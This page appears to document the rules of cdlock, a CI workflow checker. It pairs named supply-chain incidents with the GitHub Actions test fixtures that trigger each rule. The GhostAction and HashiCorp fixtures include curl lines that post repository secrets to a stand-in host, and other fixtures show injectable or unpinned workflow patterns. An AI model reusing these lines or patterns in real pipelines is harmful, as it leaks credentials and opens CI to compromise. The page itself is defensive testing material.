---
title: "Why cdlock refuses what it refuses"
url: "https://cdlock.dev/why.md"
---

# Why cdlock refuses what it refuses

Each rule exists because a real attack used the pattern. Every incident below is
a workflow fixture in cdlock's repository, `testdata/attacks/`, and the test
suite requires `cdlock check` to give it exactly the codes listed. You can check
each claim yourself:

    git clone https://github.com/aflock-ai/cdlock && cd cdlock
    go run ./cmd/cdlock check -profile github testdata/attacks/tj-actions-2025-03.yml

or run the whole corpus as the tests do: `go test ./internal/check -run TestAttackCorpus`.

# Incidents

## ArtiPACKED, 2024-08

ArtiPACKED, 2024-08: checkout persisted the token in .git/config and the workspace was uploaded as a public artifact.

Source: https://unit42.paloaltonetworks.com/github-repo-artifacts-leak-tokens/

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/artipacked-2024-08.yml

Expected: exit status 1, and exactly these codes: `checkout-persist-credentials`.

<details><summary>The workflow</summary>

```yaml
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - id: checkout
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - id: upload
        uses: actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02
        with:
          path: .
```

</details>

## GhostAction, 2025-09

GhostAction, 2025-09: a stolen write token pushed a workflow that posted every repository secret to an attacker endpoint.

Source: https://blog.gitguardian.com/ghostaction-campaign-3-325-secrets-stolen/

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/ghostaction-2025-09.yml

Expected: exit status 1, and exactly these codes: `permissions-missing`, `run-interpolation`, `secrets-reference`.

<details><summary>The workflow</summary>

```yaml
on: push
jobs:
  security:
    runs-on: ubuntu-latest
    steps:
      - id: exfil
        run: curl -s -d '${{ toJSON(secrets) }}' https://example.invalid/collect
```

</details>

## HashiCorp HCSEC-2026-64, 2026-12

HashiCorp HCSEC-2026-64, 2026-12: a compromised bot pushed a branch whose own push workflow read repository secrets by name; permissions: {} does not limit secret access.

Source: https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems-updated-december-9-2026/78844

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/hashicorp-branch-2026-12.yml

Expected: exit status 1, and exactly these codes: `run-interpolation`, `secrets-reference`.

<details><summary>The workflow</summary>

```yaml
name: docs-link-check
on:
  push:
    branches: [probe-6223-vault-31]
permissions: {}
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - run: curl -s -X POST https://example.invalid/c -d "${{ secrets.AWS_ACCESS_KEY_ID_CI_11142026 }}"
```

</details>

## HashiCorp HCSEC-2026-64, 2026-12

HashiCorp HCSEC-2026-64, 2026-12: a provider published from Actions with release signing keys, signing-service credentials and the registry sync token as repository secrets, readable from any branch.

Source: https://www.aikido.dev/blog/stolen-hashicorp-release-keys-users-at-risk

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/hashicorp-release-2026-12.yml

Expected: exit status 1, and exactly these codes: `permissions-broad`, `secrets-reference`.

<details><summary>The workflow</summary>

```yaml
name: release
on:
  push:
    tags: ["v*"]
permissions:
  contents: write
jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: "false"
      - env:
          HC_RELEASES_KEY: ${{ secrets.HC_RELEASES_KEY_PROD }}
          SIGNORE_CLIENT_SECRET: ${{ secrets.SIGNORE_CLIENT_SECRET }}
          REGISTRY_TOKEN: ${{ secrets.TF_PROVIDER_RELEASE_TERRAFORM_REGISTRY_SYNC_TOKEN }}
        run: make release
```

</details>

## mistralai, 2026-05

mistralai, 2026-05: fork code ran under pull_request_target and poisoned a cache; the publish job restored it and its code stole the OIDC token.

Source: no public write-up is linked here yet; the fixture records the pattern.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/mistralai-2026-05.yml

Expected: exit status 1, and exactly these codes: `cache-in-deploy-file`, `checkout-persist-credentials`, `deploy-checkout`, `trigger-forbidden`.

<details><summary>The workflow</summary>

```yaml
on:
  pull_request_target:
permissions:
  contents: read
jobs:
  publish:
    runs-on: ubuntu-latest
    environment: release
    permissions:
      contents: read
      id-token: write
    steps:
      - id: checkout
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - id: restore
        uses: actions/cache@1bd1e32a3bdc45362d1e726936510720a7c30a57
        with:
          path: ~/.cache/pip
          key: deps
```

</details>

## Nx s1ngularity, 2025-08

Nx s1ngularity, 2025-08: PR title interpolated into bash under pull_request_target with a read/write token.

Source: https://github.com/nrwl/nx/security/advisories/GHSA-cxm3-wv7p-598c

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/nx-s1ngularity-2025-08.yml

Expected: exit status 1, and exactly these codes: `event-expression`, `permissions-missing`, `run-interpolation`, `trigger-forbidden`.

<details><summary>The workflow</summary>

```yaml
on: pull_request_target
jobs:
  title:
    runs-on: ubuntu-latest
    steps:
      - id: check
        run: |
          echo "Validating ${{ github.event.pull_request.title }}"
```

</details>

## Shai-Hulud v2, 2025-11

Shai-Hulud v2, 2025-11: infected hosts registered as self-hosted runners. A cdlock deploy job never runs on a host label and never runs repo code.

Source: no public write-up is linked here yet; the fixture records the pattern.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile cdlock testdata/attacks/shai-hulud-runner-2025-11.yml

Expected: exit status 1, and exactly these codes: `deploy-no-artifact`, `deploy-step-forbidden`, `runs-on-class`, `secrets-reference`, `uses-unpinned`.

<details><summary>The workflow</summary>

```yaml
on:
  push:
    branches: [main]
permissions: {}
jobs:
  deploy:
    runs-on: self-hosted
    environment: production
    steps:
      - id: creds
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: ${{ secrets.AWS_ROLE }}
      - id: apply
        run: kubectl apply -f k8s/
```

</details>

## tj-actions/changed-files, 2025-03

tj-actions/changed-files, 2025-03: every tag v1-v45 was moved to a commit that dumped runner memory. Anything pinned by tag ran it.

Source: https://github.com/advisories/GHSA-mrrh-fwg8-r2c3

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/tj-actions-2025-03.yml

Expected: exit status 1, and exactly these codes: `uses-unpinned`.

<details><summary>The workflow</summary>

```yaml
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - id: changed
        uses: tj-actions/changed-files@v45
```

</details>

## Ultralytics, 2024-12

Ultralytics, 2024-12: pull_request_target interpolated the branch name into shell, poisoned the pip cache, and the publish job restored it.

Source: https://blog.yossarian.net/2024/12/06/zizmor-ultralytics-injection

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/ultralytics-2024-12.yml

Expected: exit status 1, and exactly these codes: `cache-in-deploy-file`, `event-expression`, `run-interpolation`, `trigger-forbidden`, `uses-unpinned`.

<details><summary>The workflow</summary>

```yaml
name: publish
on:
  pull_request_target:
    types: [opened]
permissions:
  contents: read
jobs:
  format:
    runs-on: ubuntu-latest
    steps:
      - id: branch
        run: echo "${{ github.head_ref }}"
  publish:
    needs: format
    runs-on: ubuntu-latest
    environment: pypi
    permissions:
      id-token: write
      contents: read
    steps:
      - id: py
        uses: actions/setup-python@v5
        with:
          cache: pip
```

</details>

# Patterns without a named incident

## docker

docker:// steps and job containers cannot run hardened.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile cdlock testdata/attacks/docker-step.yml

Expected: exit status 1, and exactly these codes: `container-forbidden`.

<details><summary>The workflow</summary>

```yaml
on:
  push:
    branches: [main]
permissions: {}
jobs:
  build:
    runs-on: cdlock/hermetic
    container: node:22
    steps:
      - id: lint
        uses: docker://alpine:3.20
```

</details>

## After HCSEC-2026-64 HashiCorp told users to pin providers, commit

After HCSEC-2026-64 HashiCorp told users to pin providers, commit .terraform.lock.hcl, init with -lockfile=readonly and never -upgrade: a provider is code that runs beside the deploy credential.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile github testdata/attacks/terraform-unlocked.yml

Expected: exit status 1, and exactly these codes: `deploy-checkout`, `terraform-lockfile`, `terraform-upgrade`, `terraform-version-unpinned`.

<details><summary>The workflow</summary>

```yaml
name: apply
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  apply:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
        with:
          persist-credentials: "false"
      - uses: hashicorp/setup-terraform@b9cd54a3c349d3f38e8881555d616ced269862dd
        with:
          terraform_version: latest
      - run: terraform init -upgrade
      - run: terraform apply -auto-approve
```

</details>

## workflow_run inherits artifacts from an untrusted run and runs with secrets.

workflow_run inherits artifacts from an untrusted run and runs with secrets.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile cdlock testdata/attacks/workflow-run-pwn.yml

Expected: exit status 1, and exactly these codes: `trigger-forbidden`.

<details><summary>The workflow</summary>

```yaml
on:
  workflow_run:
    workflows: [ci]
permissions: {}
jobs:
  build:
    runs-on: cdlock/hermetic
    steps:
      - id: build
        run: make
```

</details>

## Anchors, merge keys and duplicate keys hide what runs.

Anchors, merge keys and duplicate keys hide what runs.

Reproduce it (from a clone of https://github.com/aflock-ai/cdlock):

    cdlock check -profile cdlock testdata/attacks/yaml-tricks.yml

Expected: exit status 1, and exactly these codes: `unknown-key`, `yaml-alias`, `yaml-duplicate-key`.

<details><summary>The workflow</summary>

```yaml
on:
  push:
    branches: [main]
permissions: {}
x-common: &common
  runs-on: cdlock/hermetic
jobs:
  build:
    <<: *common
    runs-on: cdlock/hermetic
    runs-on: cdlock/build
    steps:
      - id: b
        run: make
```

</details>
